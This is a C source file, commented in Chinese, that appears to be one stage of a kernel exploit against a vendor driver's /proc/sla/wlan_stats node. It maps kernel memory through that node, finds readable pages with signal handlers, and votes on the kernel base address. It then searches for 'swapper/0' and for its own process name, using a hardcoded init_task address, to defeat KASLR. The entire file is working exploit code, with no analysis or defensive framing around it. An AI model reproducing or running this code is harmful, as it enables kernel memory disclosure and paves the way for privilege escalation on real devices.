// sladiag2.c - 决定性验证: 用窗口里 "swapper/0" 记录的指针反推 KASLR slide
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <signal.h>
#include <setjmp.h>
#include <stdint.h>
#include <sys/mman.h>
#include <sys/prctl.h>

#define INIT_TASK 0xffffffc01292e200ULL

static sigjmp_buf jb; static volatile int sbb_on = 0;
static void sbb_handler(int s) { (void)s; if (sbb_on) siglongjmp(jb, 1); _exit(2); }
static uint64_t r64(unsigned char *m, size_t o) { uint64_t v; memcpy(&v, m + o, 8); return v; }
static int cmp64(const void *a, const void *b) { uint64_t x = *(const uint64_t*)a, y = *(const uint64_t*)b; return x<y?-1:(x>y?1:0); }
static int kin(uint64_t v) { return (v>>48)==0xffffULL && (v&7)==0; }

static unsigned char *M, *OK; static uint64_t K; static size_t L, NP;

static int readq(uint64_t va, uint64_t *out) {
  if (va < K || va + 8 > K + L) return 0;
  size_t o = (size_t)(va - K);
  if (!OK[o/4096] || !OK[(o+7)/4096]) return 0;
  *out = r64(M, o); return 1;
}

static void dump_rec(size_t p, const char *tag) {
  printf("  [%s] rec@win_off=0x%zx:\n", tag, p);
  if (p < 40) return;
  size_t r = p - 40;
  printf("    bytes:");
  for (int i = 0; i < 72; i++) printf(" %02x", M[r+i]);
  printf("\n    ptr=%016llx", (unsigned long long)r64(M,r));
  uint32_t u[5]; memcpy(u, M+r+8, 20);
  printf("  u32[5]={%u,%u,%u,%u,%u}", u[0],u[1],u[2],u[3],u[4]);
  printf("  comm=[%s]\n", M+r+40);
}

static int scan_str(const char *s, size_t maxoff, int verbose, int maxhit) {
  size_t ml = strlen(s); int hits = 0;
  size_t lim = maxoff ? maxoff : L;
  for (size_t i = 0; i < NP && i*4096 < lim; i++) {
    if (!OK[i]) continue;
    size_t b = i*4096;
    size_t off = 0;
    while (off + ml <= 4096) {
      unsigned char *q = memmem(M+b+off, 4096-off, s, ml);
      if (!q) break;
      size_t p = b + (size_t)(q-(M+b));
      hits++;
      if (verbose) dump_rec(p, s);
      if (maxhit && hits >= maxhit) { printf("  [%s] 达到上限 %d 条\n", s, maxhit); return hits; }
      off = (size_t)(q-(M+b)) + 1;
    }
  }
  return hits;
}

int main(int argc, char **argv) {
  const char *base = (argc>1)?argv[1]:"sx";
  char mark[24]; snprintf(mark,sizeof mark,"%s%x",base,(unsigned)getpid());
  prctl(PR_SET_NAME, mark, 0, 0, 0);
  printf("[D2] comm=[%s] pid=%d\n", mark, getpid());

  int fd = open("/proc/sla/wlan_stats", O_RDONLY);
  if (fd<0) { perror("open"); return 1; }
  for (size_t s=(1024u<<20); s>=(16u<<20); s>>=1) { M=mmap(NULL,s,PROT_READ,MAP_SHARED,fd,0); if (M!=MAP_FAILED){L=s;break;} }
  if (M==MAP_FAILED) { perror("mmap"); return 1; }
  printf("[D2] mmap L=%zu MB\n", L>>20);

  struct sigaction sa; memset(&sa,0,sizeof sa); sa.sa_handler=sbb_handler; sigemptyset(&sa.sa_mask);
  sigaction(SIGBUS,&sa,NULL); sigaction(SIGSEGV,&sa,NULL);

  NP = L/4096; OK = calloc(NP,1); size_t okp=0;
  for (size_t i=0;i<NP;i++){ sbb_on=1; if(sigsetjmp(jb,1)==0){volatile char c=M[i*4096];(void)c;OK[i]=1;okp++;} sbb_on=0; }
  printf("[D2] pages ok=%zu (%.1f MB)\n", okp, okp*4096.0/1048576.0);

  size_t cap=4u<<20,n=0; uint64_t *kv=malloc(cap*8);
  size_t klim = 128u<<20; if (klim > L) klim = L;
  for (size_t i=0;i<NP && i*4096<klim;i++){
    if(!OK[i])continue; size_t b=i*4096;
    for(size_t o=b;o+8<=b+4096;o+=8){ uint64_t v=r64(M,o); if((v>>48)!=0xffffULL||v<=o)continue; if(n<cap)kv[n++]=(v-o)&~0xfffULL; }
  }
  uint64_t bestn=0; K=0;
  if(n){ qsort(kv,n,8,cmp64); size_t run=1; for(size_t i=1;i<=n;i++){ if(i<n&&kv[i]==kv[i-1])run++; else{ if(run>bestn){bestn=run;K=kv[i-1];} run=1; } } }
  printf("[D2] K=%016llx votes=%llu samples=%zu (limited %zuMB)\n",(unsigned long long)K,(unsigned long long)bestn,n,klim>>20);
  free(kv);
  if(!K) return 1;

  printf("\n===== 1) swapper/0 =====");
  int h = scan_str("swapper/0", 0, 1, 8);
  printf("  total swapper/0 hits = %d\n", h);

  printf("\n===== 2) 自己的 comm =====\n");
  int h2 = scan_str(mark, 0, 1, 8);
  printf("  total self hits = %d\n", h2);

  printf("\n===== 3) 窗口头 256B =====\n");
  for (int i = 0; i < 256; i += 16) {
    printf("  %08x:", i);
    for (int j = 0; j < 16; j++) printf(" %02x", M[i+j]);
    printf("\n");
  }
  return 0;
}
